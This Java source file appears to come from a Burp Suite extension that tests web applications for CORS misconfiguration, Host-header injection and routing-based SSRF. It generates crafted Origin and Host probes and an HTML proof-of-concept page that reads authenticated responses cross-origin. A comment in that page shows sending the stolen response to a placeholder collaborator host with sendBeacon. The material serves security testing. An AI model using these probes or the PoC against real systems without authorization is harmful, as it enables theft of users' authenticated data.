package io.github.begdebekir.burp.headerhavoc;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;

/** Pure CORS and Host-header test logic. */
public final class HavocLogic {
    private HavocLogic() {}

    public enum Risk { HIGH, MEDIUM, LOW, INFO, NONE }

    // ------------------------------------------------------------------ CORS

    public record OriginProbe(String label, String origin, Risk riskWithCredentials, String why) {}

    public static List<OriginProbe> origins(String host, boolean https, String rand) {
        return origins(host, https, rand, List.of());
    }

    /**
     * Origin probes. Besides the target host, every origin the application already trusts (taken from the request's own
     * Origin / Referer, e.g. the front-end of an API) is used as a base, because allow-lists are written for those.
     */
    public static List<OriginProbe> origins(String host, boolean https, String rand, List<String> trustedOrigins) {
        String scheme = https ? "https" : "http";
        String evil = "hh" + rand + "-evil.example";
        List<OriginProbe> l = new ArrayList<>();
        l.add(new OriginProbe("Arbitrary origin", scheme + "://" + evil, Risk.HIGH,
                "Any website can read authenticated responses."));
        l.add(new OriginProbe("null origin", "null", Risk.HIGH,
                "Sandboxed iframes and data: URLs send Origin: null, so any attacker page can read authenticated responses."));
        java.util.LinkedHashMap<String, String> bases = new java.util.LinkedHashMap<>();
        bases.put(host.toLowerCase(Locale.ROOT), scheme);
        for (String o : trustedOrigins) {
            if (o == null) continue;
            java.util.regex.Matcher m = java.util.regex.Pattern.compile("^(https?)://([^/:?#]+)").matcher(o.trim().toLowerCase(Locale.ROOT));
            if (m.find()) bases.putIfAbsent(m.group(2), m.group(1));
        }
        boolean first = true;
        for (var e : bases.entrySet()) {
            String bare = e.getKey(), sch = e.getValue();
            String apex = bare.startsWith("www.") ? bare.substring(4) : bare;
            String tag = first ? "" : " (trusted origin " + bare + ")";
            l.add(new OriginProbe("Trusted host used as prefix" + tag, sch + "://" + apex + "." + evil, Risk.HIGH,
                    "The allow-list matches the beginning of the origin; an attacker registers " + apex + ".<attacker-domain>."));
            l.add(new OriginProbe("Unanchored suffix" + tag, sch + "://hh" + rand + apex, Risk.HIGH,
                    "The allow-list matches the end of the origin; an attacker registers a domain ending in " + apex + "."));
            l.add(new OriginProbe("Special character confusion" + tag, sch + "://" + apex + "_." + evil, Risk.HIGH,
                    "The origin parser accepts '_' after the trusted host, which some browsers send."));
            l.add(new OriginProbe("Any subdomain trusted" + tag, sch + "://hh" + rand + "." + apex, Risk.LOW,
                    "Every subdomain is trusted: an XSS or takeover on any subdomain gives cross-origin read access."));
            if (sch.equals("https")) {
                l.add(new OriginProbe("HTTP origin trusted" + tag, "http://" + bare, Risk.MEDIUM,
                        "A plain-HTTP origin is trusted: a network attacker can inject script into http://" + bare + " and read HTTPS responses."));
            }
            first = false;
        }
        return l;
    }

    public record CorsResult(boolean reflected, boolean wildcard, boolean credentials) {}

    public static CorsResult evaluate(String sentOrigin, String acao, String acac) {
        boolean creds = acac != null && acac.trim().equalsIgnoreCase("true");
        if (acao == null) return new CorsResult(false, false, creds);
        String a = acao.trim();
        return new CorsResult(a.equalsIgnoreCase(sentOrigin), a.equals("*"), creds);
    }

    /** Effective risk of a probe given the server's answer. */
    public static Risk risk(OriginProbe p, CorsResult r) {
        if (!r.reflected()) return Risk.NONE;
        if (r.credentials()) return p.riskWithCredentials();
        return p.riskWithCredentials() == Risk.HIGH ? Risk.LOW : Risk.INFO;
    }

    // ----------------------------------------------------------- Host header

    public record HostProbe(String label, String header, String value, boolean replaceHost) {}

    public static List<HostProbe> hostProbes(String realHost, String canary) {
        List<HostProbe> l = new ArrayList<>();
        l.add(new HostProbe("X-Forwarded-Host", "X-Forwarded-Host", canary, false));
        l.add(new HostProbe("X-Host", "X-Host", canary, false));
        l.add(new HostProbe("X-Forwarded-Server", "X-Forwarded-Server", canary, false));
        l.add(new HostProbe("X-HTTP-Host-Override", "X-HTTP-Host-Override", canary, false));
        l.add(new HostProbe("X-Original-Host", "X-Original-Host", canary, false));
        l.add(new HostProbe("Forwarded host=", "Forwarded", "host=" + canary, false));
        l.add(new HostProbe("Host header replaced", "Host", canary, true));
        l.add(new HostProbe("Host with injected port", "Host", realHost + ":" + canary.replace(".", "-"), true));
        l.add(new HostProbe("Host with @ (userinfo)", "Host", realHost + "@" + canary, true));
        return l;
    }

    /** Where the canary shows up in a raw response (headers and body). */
    public static List<String> reflections(String rawResponse, String canary) {
        List<String> where = new ArrayList<>();
        if (rawResponse == null) return where;
        int split = rawResponse.indexOf("\r\n\r\n");
        if (split < 0) split = rawResponse.indexOf("\n\n");
        String headers = split < 0 ? rawResponse : rawResponse.substring(0, split);
        String body = split < 0 ? "" : rawResponse.substring(split);
        String c = canary.toLowerCase(Locale.ROOT);
        String c2 = canary.replace(".", "-").toLowerCase(Locale.ROOT);
        for (String line : headers.split("\r?\n")) {
            String lower = line.toLowerCase(Locale.ROOT);
            if (lower.contains(c) || lower.contains(c2)) {
                int colon = line.indexOf(':');
                where.add("header " + (colon > 0 ? line.substring(0, colon) : line));
            }
        }
        String lb = body.toLowerCase(Locale.ROOT);
        if (lb.contains(c) || lb.contains(c2)) {
            if (java.util.regex.Pattern.compile("(href|src|action|content)\\s*=\\s*[\"']?(https?:)?//("
                    + java.util.regex.Pattern.quote(c) + "|" + java.util.regex.Pattern.quote(c2) + ")").matcher(lb).find())
                where.add("body URL (link/script/form)");
            else where.add("body");
        }
        return where;
    }

    public static boolean cacheable(String rawResponseHeaders) {
        String h = rawResponseHeaders.toLowerCase(Locale.ROOT);
        if (h.contains("cache-control: no-store") || h.contains("cache-control: private")) return false;
        return h.contains("\nage:") || h.contains("x-cache") || h.contains("cf-cache-status") || h.contains("x-varnish")
                || h.contains("x-served-by") || h.contains("x-cache-hits") || h.contains("akamai-cache-status")
                || (h.contains("cache-control:") && (h.contains("public") || h.contains("max-age=") || h.contains("s-maxage")));
    }

    // ------------------------------------------------ routing-based SSRF

    public static final List<String> ROUTING_PROBES = List.of("Host header", "absolute URL in the request line", "X-Forwarded-Host", "duplicate Host header");

    public static burp.api.montoya.http.message.requests.HttpRequest routingRequest(String probe, burp.api.montoya.http.message.requests.HttpRequest req, String host) {
        return switch (probe) {
            case "Host header" -> req.withUpdatedHeader("Host", host);
            case "absolute URL in the request line" -> req.withPath("http://" + host + (req.path().startsWith("/") ? req.path() : "/" + req.path()));
            case "X-Forwarded-Host" -> req.hasHeader("X-Forwarded-Host") ? req.withUpdatedHeader("X-Forwarded-Host", host) : req.withAddedHeader("X-Forwarded-Host", host);
            default -> req.withAddedHeader("Host", host);
        };
    }

    public static String routingDescription(String probe, String host) {
        return switch (probe) {
            case "Host header" -> "Host: " + host;
            case "absolute URL in the request line" -> "the absolute-form request target http://" + host + "/…";
            case "X-Forwarded-Host" -> "X-Forwarded-Host: " + host;
            default -> "a second Host: " + host + " header";
        };
    }

    public static boolean resetLike(String path) {
        return path.toLowerCase(Locale.ROOT).matches(".*(reset|forgot|recover|password|passwd|invite|verify|confirm|activation|magic).*");
    }

    /**
     * Proof-of-concept page for a CORS finding: reads the response cross-origin with the victim's cookies. Must be served from
     * {@code origin} (or, for the null origin, from anywhere: it uses a sandboxed iframe). Values are embedded as JS string literals.
     */
    public static String corsPoc(String url, String method, String contentType, String body, String origin, boolean credentials) {
        String m = method == null || method.isBlank() ? "GET" : method.toUpperCase();
        boolean hasBody = body != null && !body.isEmpty() && !m.equals("GET") && !m.equals("HEAD");
        StringBuilder js = new StringBuilder();
        js.append("var u=").append(jsString(url)).append(";\n");
        js.append("fetch(u,{method:").append(jsString(m)).append(",credentials:").append(jsString(credentials ? "include" : "omit"));
        if (hasBody) {
            js.append(",headers:{'Content-Type':").append(jsString(contentType == null ? "application/x-www-form-urlencoded" : contentType)).append("}");
            js.append(",body:").append(jsString(body));
        }
        js.append("}).then(function(r){return r.text()}).then(function(t){\n")
                .append("  document.getElementById('out').textContent=t;\n")
                .append("  // To prove impact remotely, send it to a server you control, e.g.\n")
                .append("  // navigator.sendBeacon('https://YOUR-COLLABORATOR/log',t);\n")
                .append("}).catch(function(e){document.getElementById('out').textContent='Blocked: '+e});\n");
        String title = "CORS proof of concept";
        String note = "null".equals(origin)
                ? "The server trusts the <code>null</code> origin: this page runs the request from a sandboxed iframe, whose origin is null. Host it anywhere."
                : "Host this page on <code>" + htmlEsc(origin) + "</code> (an origin the server trusts), open it in a browser that is logged in to the target.";
        String script = "<script>\n" + js + "</script>";
        String inner = "<pre id=\"out\">Loading…</pre>" + script;
        String bodyHtml = "null".equals(origin)
                ? "<iframe sandbox=\"allow-scripts\" style=\"width:100%;height:70vh\" srcdoc=\"" + htmlEsc("<pre id=\"out\">Loading…</pre>" + script) + "\"></iframe>"
                : inner;
        return "<!DOCTYPE html>\n<html><head><meta charset=\"utf-8\"><title>" + title + "</title></head><body>\n<h1>" + title + "</h1>\n<p>"
                + note + "</p>\n<p>Target: <code>" + htmlEsc(m + " " + url) + "</code></p>\n" + bodyHtml + "\n</body></html>\n";
    }

    static String jsString(String s) {
        StringBuilder sb = new StringBuilder("'");
        for (char c : String.valueOf(s).toCharArray()) {
            if (c == '\'' || c == '\\') sb.append('\\').append(c);
            else if (c == '<') sb.append("\\x3c");
            else if (c == '>') sb.append("\\x3e");
            else if (c == '\n') sb.append("\\n");
            else if (c == '\r') sb.append("\\r");
            else if (c < 0x20 || c == 0x2028 || c == 0x2029) sb.append(String.format("\\u%04x", (int) c));
            else sb.append(c);
        }
        return sb.append('\'').toString();
    }

    static String htmlEsc(String s) {
        return String.valueOf(s).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace("\"", "&quot;");
    }
}
